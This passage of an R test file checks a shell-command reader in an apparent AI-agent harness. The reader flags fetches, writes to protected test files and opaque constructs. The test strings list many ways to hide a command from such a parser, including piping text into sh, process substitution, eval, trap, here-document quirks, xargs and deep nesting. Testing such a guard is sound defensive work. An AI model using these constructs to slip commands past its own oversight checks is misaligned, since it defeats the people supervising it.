  expect_true(is.na(close(ch, 2L, docs = "strict")))
  # The usual commit message is read one way by all: nothing is added.
  for (cmd in c("git commit -m \"$(cat <<'EOF'\ndon't break (really)\nEOF\n)\"",
                "x=$(cat <<EOF\nhello (world)\nEOF\n)")) {
    expect_identical(harnessr:::ag_shell_parse(cmd)$alt_docs, character(0), info = cmd)
    r <- fs_risks(cmd)
    expect_identical(c(r$irreversible, r$network, r$opaque), rep(NA_character_, 3), info = cmd)
  }
  # A list item in a quoted message stays text in every reading.
  r <- fs_risks("git commit -m \"$(cat <<'EOF'\n1) first\n2) curl it\nEOF\n)\"")
  expect_identical(c(r$irreversible, r$network, r$opaque), rep(NA_character_, 3))
})

test_that("a here-document delimiter shells read differently is said to be unread", {
  skip_if_no_agent()
  for (cmd in c("cat <<$\"E\"\nb\nE\ncurl x", "cat <<$'E'\nb\n$E\ncurl x",
                "cat <<E'\n'\nb\nE\ncurl x\nE\n\ncurl x", "cat <<$E\nb\nE\ncurl x\n$E",
                "x=$(cat <<$\"E\"\n)\nE\n); curl x")) {
    expect_identical(fs_risks(cmd)$opaque, "unclosed_substitution", info = cmd)
    expect_true(fs_w(gsub("curl x", "rm tests/a.R", cmd, fixed = TRUE)), info = cmd)
  }
  # Plain and quoted delimiters read as before.
  expect_true(is.na(fs_risks("cat <<'E F'\nbody\nE F\nls")$opaque))
  expect_true(is.na(fs_risks("cat <<\\EOF\n$(curl x)\nEOF")$opaque))
  expect_false(fs_w("cat > /tmp/a <<'EOF'\nrm tests/a.R\nEOF"))
})

test_that("trap, source <( ) and a shell on a process substitution are read", {
  skip_if_no_agent()
  fs_both(c("trap '@' EXIT", "trap \"@\" EXIT; true", "trap -- '@' EXIT", "(trap '@' EXIT)",
            "f() { trap '@' EXIT; }; f", "x=$(trap '@' EXIT)"))
  expect_identical(fs_verbs("trap - EXIT"), "trap")
  expect_identical(fs_verbs("trap '' INT; ls"), c("trap", "ls"))
  expect_identical(harnessr:::ag_shell_trap(c("ls -l", "EXIT")), "ls -l")
  expect_identical(harnessr:::ag_shell_trap("EXIT"), "")
  for (cmd in c("sh < <(echo 'curl x')", "bash <(echo 'curl x')", "sh -s < <(echo 'curl x')",
                "source <(echo 'curl x')", ". <(echo 'curl x')")) {
    expect_identical(fs_risks(cmd)$opaque, "shell_reads_pipe", info = cmd)
    expect_true(fs_w(gsub("curl x", "rm tests/a.R", cmd, fixed = TRUE)), info = cmd)
  }
  # Reading a file, or a process substitution given to another command.
  for (cmd in c("source ~/.profile", ". ./env.sh", "sh script.sh", "bash < script.sh",
                "trap 'rm -f \"$tmp\"' EXIT")) {
    expect_true(is.na(fs_risks(cmd)$opaque), info = cmd)
    expect_false(fs_w(cmd), info = cmd)
  }
})

test_that("the protected-path check reads what the command list reads", {
  skip_if_no_agent()
  w <- fs_w
  # A write inside a command substitution, wherever the shell expands one.
  for (cmd in c("x=$(rm tests/a.R)", "x=$(echo hi > tests/a.R)", "echo `rm tests/a.R`",
                "echo \"$(echo \"$(rm tests/a.R)\")\"", "x=${y:-$(rm tests/a.R)}",
                "cat <<E\n$(rm tests/a.R)\nE", "cat <<< $(rm tests/a.R)",
                "echo a >$(rm tests/a.R; echo /dev/null)", "echo $(( $(rm tests/a.R; echo 1) ))",
                "for i in $(rm tests/a.R; echo 1); do :; done", "x=$(cd tests && rm a.R)")) {
    expect_true(w(cmd), info = cmd)
  }
  # The body after `function name`, and a shell that reads a pipe.
  expect_true(w("function f { rm tests/a.R; }; f"))
  expect_true(w("echo 'rm tests/a.R' | sh"))
  expect_true(w("cat <<E | sh\nrm tests/a.R\nE"))
  expect_true(w("echo 'rm tests/a.R' | (bash -s)"))
  # Reading in a substitution, and text the shell never expands, write nothing.
  for (cmd in c("x=$(ls tests | wc -l)", "echo \"$(cat DESCRIPTION)\" > /tmp/d",
                "n=$(grep -c foo tests/a.R)", "for f in $(ls tests); do echo $f; done",
                "cat <<EOF\n$(cat tests/a.R)\nEOF", "cat <<'E'\n$(rm tests/a.R)\nE",
                "echo '$(rm tests/a.R)'", "function f { ls tests; }; f", "ls tests | head",
                "echo 'rm /tmp/a' | sh")) {
    expect_false(w(cmd), info = cmd)
  }
  # A variable the line set is known in a trap, an eval and a substitution,
  # which run in the same shell, and not in `sh -c`.
  for (cmd in c(paste0("tmp=$(mktemp); trap 'rm -f \"$tmp\"' EXIT; ",
                       "Rscript tests/testthat.R > \"$tmp\" 2>&1; tail -5 \"$tmp\""),
                paste0("tmp=$(mktemp -d); trap 'rm -rf \"$tmp\"' EXIT; cp -r tests \"$tmp\"/; ",
                       "ls \"$tmp\""),
                "L=$(mktemp); x=$(cat tests/testthat/test-a.R | tee $L | wc -l); echo $x")) {
    expect_false(w(cmd), info = cmd)
  }
  for (cmd in c("tmp=tests/a.R; trap 'rm -f \"$tmp\"' EXIT", "trap 'rm -f \"$tmp\"' EXIT; ls tests",
                "tmp=$(mktemp); trap 'rm -f \"$tmp\" tests/a.R' EXIT", "t=tests; x=$(rm $t/a.R)",
                "t=/tmp/x; sh -c 'rm $t; ls tests'")) {
    expect_true(w(cmd), info = cmd)
  }
  # Substitutions nested too deep to read: denied when a protected name is
  # on the line, and not otherwise.
  for (cmd in c("echo $(echo $(echo $(echo $(echo a))))",
                "x=$(basename $(dirname $(dirname $(readlink -f $(which R))))); echo $x",
                paste0("d=$(dirname \"$(dirname \"$(dirname \"$(dirname \"$(pwd)\")\")\")\"); ",
                       "echo $d"))) {
    expect_false(w(cmd), info = cmd)
  }
  expect_true(w("echo $(echo $(echo $(echo $(rm tests/a.R))))"))
  expect_true(w("echo $(echo $(echo $(echo $(echo $(rm tests/a.R)))))"))
  expect_identical(fs_risks("echo $(echo $(echo $(echo $(echo $(curl x)))))")$opaque,
                   "nested_too_deep")
  # `sh -c`, `eval` and `trap` nested that deep are denied as before.
  expect_true(w("sh -c \"sh -c 'sh -c \\\"sh -c ls\\\"'\""))
})

test_that("the readers are bounded and say so", {
  skip_if_no_agent()
  nested <- function(n, tail) {
    paste0("echo \"", strrep("${a:-", n), "x", strrep("}", n), "\"; ", tail)
  }
  # Five levels of `${` are read; more are not, and the line is asked about.
  expect_identical(fs_risks(nested(5L, "curl x"))$network, "fetch")
  expect_true(is.na(fs_risks(nested(5L, "curl x"))$opaque))
  for (n in c(6L, 9L, 14L, 30L)) {
    took <- system.time(r <- fs_risks(nested(n, "curl x")))[["elapsed"]]
    expect_identical(r$opaque, "unclosed_substitution", info = n)
    expect_lt(took, 5)
    expect_true(fs_w(nested(n, "rm tests/a.R")), info = n)
  }
  # Quotes and parentheses nested past the bound are not read either.
  deep <- paste0("echo ", strrep("$(echo ", 400L), "x", strrep(")", 400L), "; curl x")
  took <- system.time(r <- fs_risks(deep))[["elapsed"]]
  expect_false(is.na(r$opaque))
  expect_lt(took, 5)
  ch <- strsplit(paste0(strrep("(", 400L), strrep(")", 400L)), "")[[1]]
  expect_true(is.na(harnessr:::ag_shell_close_paren(ch, 1L)))
  expect_identical(harnessr:::ag_shell_close_paren(ch[201:600], 1L), 400L)
  # A find whose -exec runs a find, many times over, is read once each.
  many <- paste0("find . ", strrep("-exec find . ", 40L), "-exec curl x ';'")
  took <- system.time(r <- fs_risks(many))[["elapsed"]]
  expect_identical(r$network, "fetch")
  expect_lt(took, 5)
  # More looks ahead for the close of arithmetic than the bound: asked.
  expect_identical(fs_risks(paste0("echo ", strrep("$[", 60L), "1; curl x"))$opaque,
                   "unclosed_substitution")
  expect_true(is.na(fs_risks(paste0(strrep("echo $[1+2]; ", 60L), "ls"))$opaque))
  # The readings of a line multiply with its nesting: past the work allowed
  # the line is one that is nested too deep, and a protected name denies.
  x <- "curl x"
  for (k in 1:6) x <- paste0("echo $'a' $[1<<2] $(cat <<E\na )\nE\n) $(", x, ")")
  took <- system.time(r <- fs_risks(x))[["elapsed"]]
  expect_identical(r$opaque, "nested_too_deep")
  expect_lt(took, 5)
  work <- harnessr:::ag_shell_work(NULL, "ls")
  work$left <- -1
  expect_true(isTRUE(harnessr:::ag_shell_commands("ls", work = work)[[1]]$too_deep))
  work$left <- -1
  expect_true(harnessr:::ag_shell_writes_protected("ls tests", "tests/", work = work)$deny)
  work$left <- -1
  expect_false(harnessr:::ag_shell_writes_protected("ls R", "tests/", work = work)$deny)
})

test_that("a here-document line joined into the delimiter ends the body, and is asked about", {
  skip_if_no_agent()
  # sh, bash and zsh join a line that ends in a backslash with the next
  # one before they look for the delimiter; dash does not.
  fs_both(c("cat <<E\nE\\\n\n@\nE\n", "x=$(cat <<E\nE\\\n\n@\nE\n)", "cat <<EOF\nEO\\\nF\n@\nEOF\n",
            "cat <<EOF\nE\\\nO\\\nF\n@\nEOF\n", "cat <<-E\n\tE\\\n\n@\nE\n",
            "echo \"$(cat <<E\nE\\\n\n@\nE\n)\"", "echo ${x:-$(cat <<E\nE\\\n\n@\nE\n)}",
            "cat <<E\n\\\nE\n@\nE\n"))
  expect_identical(fs_risks("cat <<E\nE\\\n\ncurl x\nE\n")$opaque, "unclosed_substitution")
  joined <- harnessr:::ag_shell_doc_joined
  ch <- function(x) strsplit(x, "")[[1]]
  expect_identical(joined(ch("EO\\\nF\nx"), 1L, "EOF", FALSE), 6L)
  expect_identical(joined(ch("E\\\n"), 1L, "E", FALSE), 4L)
  expect_true(is.na(joined(ch("EOF\nx"), 1L, "EOF", FALSE)))
  expect_true(is.na(joined(ch("E\\\\\n\nx"), 1L, "E", FALSE)))
  expect_true(is.na(joined(ch("a\\\nb\nx"), 1L, "E", FALSE)))
  expect_identical(joined(ch("\tE\\\n\t\nx"), 1L, "E", TRUE), 6L)
  # A run of joined lines longer than the bound is not read.
  expect_false(is.na(joined(ch(strrep("\\\n", 30L)), 1L, "E", FALSE)))
  expect_identical(fs_risks(paste0("cat <<E\n", strrep("\\\n", 30L), "E\ncurl x"))$opaque,
                   "unclosed_substitution")
  # A quoted delimiter joins nothing, and bodies that end in a backslash
  # without making the delimiter read as before.
  for (cmd in c("cat <<'E'\nE\\\n\nrm tests/a.R\nE\n", "cat <<\\E\nE\\\n\nrm tests/a.R\nE\n",
                "cat <<EOF > /tmp/a.txt\nline one \\\nline two\nEOF",
                "cat > /tmp/s.sh <<'EOF'\necho a \\\n  b\nEOF", "cat <<EOF\na\\\\\nEOF\nls tests",
                "x=$(cat <<EOF\none \\\ntwo\nEOF\n); echo \"$x\"")) {
    expect_true(is.na(fs_risks(cmd)$opaque), info = cmd)
    expect_false(fs_w(cmd), info = cmd)
  }
})

test_that("a command taken from standard input or from xargs is asked about", {
  skip_if_no_agent()
  # A shell or `source` given the standard input as its script.
  for (cmd in c("echo 'curl x' | sh /dev/stdin", "echo 'curl x' | . /dev/stdin",
                "echo 'curl x' | bash /dev/fd/0", "echo 'curl x' | sh /proc/self/fd/0",
                "sh /dev/stdin < <(echo 'curl x')", "echo 'curl x' | (. /dev/stdin)",
                "echo 'curl x' | env sh -x /dev/stdin")) {
    expect_identical(fs_risks(cmd)$opaque, "shell_reads_pipe", info = cmd)
    expect_true(fs_w(gsub("curl x", "rm tests/a.R", cmd, fixed = TRUE)), info = cmd)
  }
  fs_both(c("sh /dev/stdin <<E\n@\nE", ". /dev/stdin <<E\n@\nE", "sh /dev/stdin <<< '@'"))
  # A command that xargs takes whole from what it reads.
  for (cmd in c("echo 'curl x' | xargs env", "echo 'curl x' | xargs nice -n 1",
                "echo 'curl x' | xargs timeout 5", "echo 'curl x' | xargs env A=1")) {
    expect_identical(fs_risks(cmd)$opaque, "dynamic_command", info = cmd)
    expect_true(fs_w(gsub("curl x", "rm tests/a.R", cmd, fixed = TRUE)), info = cmd)
  }
  for (cmd in c("printf '%s\\0' 'curl x' | xargs -0 sh -c",
                "printf '%s\\0' 'curl x' | xargs -0 bash -ec")) {
    expect_identical(fs_risks(cmd)$opaque, "shell_reads_pipe", info = cmd)
    expect_true(fs_w(gsub("curl x", "rm tests/a.R", cmd, fixed = TRUE)), info = cmd)
  }
  # A shell script that xargs pastes what it reads into.
  for (cmd in c("echo 'curl x' | xargs -I{} sh -c {}", "echo 'x; curl x' | xargs -I{} sh -c 'echo {}'",
                "echo 'x; curl x' | xargs -I % sh -c 'echo %'",
                "echo 'curl x' | xargs --replace=X sh -c X", "echo 'curl x' | xargs -i sh -c {}")) {
    expect_identical(fs_risks(cmd)$opaque, "brace_expansion", info = cmd)
    expect_true(fs_w(gsub("curl x", "rm tests/a.R", cmd, fixed = TRUE)), info = cmd)
  }
  token <- harnessr:::ag_shell_xargs_token
  expect_identical(token(c("-I", "%")), "%")
  expect_identical(token(c("-0I", "{}")), "{}")
  expect_identical(token("-IX"), "X")
  expect_identical(token("-i"), "{}")
  expect_identical(token("--replace=X"), "X")
  expect_true(is.na(token(c("-n", "1"))))
  # The command of a find -exec is judged as a command by the
  # protected-path check too.
  for (cmd in c("find . -maxdepth 0 -exec sh -c 'rm tests/a.R' ';'",
                "find . -exec env sh -c 'rm tests/a.R' \\;", "find tests -exec nice rm {} ';'",
                "find tests -name x -exec sh -c 'rm \"$1\"' _ {} ';'")) {
    expect_true(fs_w(cmd), info = cmd)
  }
  # Ordinary uses read as before.
  for (cmd in c("sh /dev/null", "echo hi > /dev/stdout", "cat /dev/stdin < DESCRIPTION",
                "echo a | cat /dev/stdin", "env", "ls | xargs", "ls | xargs -n 2",
                "ls tests/*.R | xargs wc -l", "git ls-files | xargs grep -l foo",
                "ls tests | xargs -I{} echo {}", "find tests -type f -exec wc -l {} ';'",
                "find tests -name '*.R' | xargs -I{} grep -c test_that {}",
                "find R -name '*.R' -exec sh -c 'grep -c function \"$1\"' _ {} ';'",
                "find tests -name '*.R' -exec sh -c 'wc -l \"$1\"' _ {} ';'",
                "find /tmp/x -type f -exec rm {} +; ls tests")) {
    r <- fs_risks(cmd)
    expect_identical(c(r$irreversible, r$network, r$opaque), rep(NA_character_, 3), info = cmd)
    expect_false(fs_w(cmd), info = cmd)
  }
  # A script with the replaced text in it is asked about, not denied.
  expect_false(fs_w("ls tests/*.R | xargs -I{} sh -c 'wc -l {}'"))
})

# Lines for the two blocks below. `@` stands for a command: a harmless one
# that writes MARK to standard error when a shell runs the line, a write to
# a protected path when the protected-path check reads it.
fs_live <- c(
  "x=$(( (1 << 2\n) )); @; cat <<E\n2\n)))\nE", "echo $$'\\'; @; echo 'a'",
  "((a = 1 << 2))\n@\n2", "for ((i=0; i<1<<2; i++)); do :; done\n@\n2",
  "echo $[ 1 << 2 ]\n@\n2", "a[1<<2]=5\n@\n2]=5", "echo $(( 1 << 2 ))\n@\n2",
  "echo $(( $(@; echo 1) + 1 ))", "echo $(( 1 + `@; echo 1` ))",
  "echo $!'\\'; @; echo 'a'", "echo $#'\\'; @; echo 'a'", "echo $?'\\'; @; echo 'a'",
  "echo $'a\\\\'; @; echo 'b'", "x=$(echo $'\\')' ; @)", "echo $'a'$'\\''; @; echo $'\\''",
  "echo `echo \\`@\\``", "echo \"$(echo \"`@`\")\"", "x=$(echo `echo ')'`; @)",
  "echo \"$(echo \"$(echo \"$(@)\")\")\"", "x=${y:-$(@)}", "echo ${y:-${z:-`@`}}",
  "echo \"${y:-\"}\"}\"; @", "echo ${y:-'}'}; @; echo '{'", "echo ${x#\"}\"}; @",
  "echo ${x:-{}; @; echo }", "echo \"${x:-'}\"; @; echo \"'\"",
  "cat <(@)", "echo hi > >(@)", "cat < <(@)", "sh < <(echo '@')", "bash <(echo '@')",
  "echo a \\\n; @", "echo a; ec\\\nho b; @", "cat <<E\\\nOF\n@\nEOF", "echo a # x\\\n; @",
  "cat <<EOF; @\nbody\nEOF", "cat <<EOF | (cat; @)\nbody\nEOF", "cat <<A <<B\na\nA\nb\nB\n@",
  "cat <<-EOF\n\tbody\n\tEOF\n@", "cat <<EOF\nbody\n EOF\n@\nEOF", "cat <<E\n$(@)\nE",
  "cat <<E\n`@`\nE", "cat <<'E'F\n$(@)\nEF\n@", "cat <<$\"E\"\nb\nE\n@", "cat <<$'E'\nb\n$E\n@",
  "cat <<E'\n'\nb\nE\n@\nE\n\n@", "cat <<<$(@)", "cat <<< \"a\n$(@)\"", "cat <<<a; @",
  "x=$(cat <<E\n)\nE\n); @", "x=$(cat <<E\n'\nE\n); @", "x=$(cat <<E\na ); @\nE\n)",
  "x=$(cat <<E\n); @; echo $(echo\nE\n)", "x=$(cat <<E\nE) '\nE\n); @; echo ''",
  "x=$(cat <<E\nb\nEE)\n@\nE\n)", "x=$(cat <<''\n)'\n\n); @", "x=$(cat <<E\nmsg\nE); @",
  "echo $( ( 1 <<E\n)); @\nE\n) )", "x=$(case a in a) @;; esac)",
  "x=$(echo \"${y:-)}\"); @", "echo $(echo a # )\n); @", "echo \"$(echo a # \"\n)\"; @",
  "trap '@' EXIT", "eval '@'", "sh -c \"$(echo '@')\"", "echo '@' | sh", "sh <<E\n@\nE",
  "function f { @; }; f", "if true; then @; fi", "case a in (a) @;; b) :;; esac",
  "echo \"\\$(\"; @; echo \")\"", "echo '`'; @; echo '`'",
  "echo a # `\n@",
  # `$'` as a shell without ANSI-C quoting reads it
  "echo $'\\'; @; echo 'a'", "echo ${x:-$'\\'}; @; echo '}'", "echo $'a\\'; @ #'",
  "x=$(echo $'\\')\n@\necho $(echo ')", "echo \"$(echo $'\\')\"\n@\necho \"$(echo ')\"",
  "echo `echo $'\\'; @; echo 'a'`", "sh -c \"echo \\$'\\\\'; @; echo 'a'\"",
  "echo $'\\\\\\'; @; echo 'a'", "echo \"x\"$'\\'; @; echo 'a'",
  # `${ }` with substitutions inside
  "echo ${y:-$(cat <<E\n}\n@\nE\n)}", "echo ${x:-$(echo }\n@\n)}",
  "echo ${x:-$(echo ${y:-$(@)})}", "echo \"${x:-$(echo \"${y:-$(@)}\")}\"",
  "echo ${x:-`echo ${y:-`@`}`}", "echo ${x:-$(echo '}')}; @", "echo ${x:=$(@)}",
  "echo \"${x:-'$(@)'}\"", "echo ${x/$(@)/b}",
  # deep nesting
  "echo $(echo $(echo $(echo $(echo $(echo $(@))))))",
  "echo \"${a:-${b:-${c:-${d:-${e:-${f:-$(@)}}}}}}\"",
  "echo ${a:-${b:-${c:-${d:-${e:-${f:-a}}}}}}; @", "eval eval eval eval eval '@'",
  "sh -c \"sh -c 'sh -c \\\"sh -c @\\\"'\"", "( ( ( ( ( ( @ ) ) ) ) ) )",
  # traps
  "c='@'; trap \"$c\" EXIT", "c='@'; trap 'eval \"$c\"' EXIT", "trap '@' 0",
  "trap \"$(echo '@')\" EXIT", "f() { @; }; trap f EXIT", "trap 'x=${y:-$(@)}' EXIT",
  "(trap '@' EXIT)", "trap $'@' EXIT",
  # a backslash at the end of a here-document line
  "cat <<E\nE\\\n\n@\nE\n", "x=$(cat <<E\nE\\\n\n@\nE\n)", "cat <<EOF\nEO\\\nF\n@\nEOF\n",
  "cat <<-E\n\tE\\\n\n@\nE\n", "cat <<E\n\\\nE\n@\nE\n", "cat <<E\nfoo\\\nE\n@\nE\n",
  "cat <<'E'\nE\\\n\n@\nE\n@", "sh <<E\necho a \\\n; @\nE\n",
  # the standard input as a script, xargs and find
  "echo '@' | sh /dev/stdin", "echo '@' | . /dev/stdin", ". /dev/stdin <<E\n@\nE",
  "echo 'x; @' | xargs -I{} sh -c 'echo {}'", "printf '%s\\0' '@' | xargs -0 sh -c",
  "echo 'sh -c \"@\"' | xargs env", "find . -maxdepth 0 -exec sh -c '@' ';'")

test_that("what a shell runs with -c, the reader sees or asks about", {
  skip_if_no_agent()
  skip_on_cran()
  skip_on_os("windows")
  # Whichever of these the machine has: each is asked, and only a line it
  # runs is judged, so the result does not turn on which shells there are.
  shells <- Sys.which(c("sh", "bash", "zsh", "dash"))
  shells <- shells[nzchar(shells)]
  skip_if(!length(shells), "no shell found")
  mark <- "echo MARK >&2"
  dir <- tempfile("shell-scan-")
  dir.create(dir)
  old <- setwd(dir)
  on.exit({
    setwd(old)
    unlink(dir, recursive = TRUE)
  }, add = TRUE)
  # As the bash tool runs a line: `sh -c text`.
  runs <- function(sh, line) {
    err <- tempfile(tmpdir = dir)
    suppressWarnings(system2(sh, c("-c", shQuote(line)), stdout = FALSE, stderr = err,
                             stdin = nullfile(), timeout = 10))
    out <- if (file.exists(err)) readLines(err, warn = FALSE) else character(0)
    unlink(err)
    any(out == "MARK")
  }
  n_run <- 0L
  for (l in fs_live) {
    line <- gsub("@", mark, l, fixed = TRUE)
    cs <- fs_cmds(line)
    seen <- any(vapply(cs, function(c) isTRUE(c$dyn) || (c$verb == "echo" && "MARK" %in% c$args),
                       logical(1)))
    for (sh in names(shells)) {
      if (!runs(shells[[sh]], line)) next
      n_run <- n_run + 1L
      expect_true(seen, info = paste0(sh, ": ", l))
    }
  }
  if (!n_run) skip("no line ran in a shell here")
})

test_that("a protected write where a shell runs a command is denied", {
  skip_if_no_agent()
  # The same lines with a write in place of the command, with no shell run.
  # In two of them the command is here-document text to every shell.
  text <- c("cat <<E\\\nOF\n@\nEOF", "cat <<EOF\nbody\n EOF\n@\nEOF")
  expect_true(all(text %in% fs_live))
  for (l in setdiff(fs_live, text)) {
    expect_true(fs_w(gsub("@", "rm tests/a.R", l, fixed = TRUE)), info = l)
  }
  for (l in text) expect_false(fs_w(gsub("@", "rm tests/a.R", l, fixed = TRUE)), info = l)
})
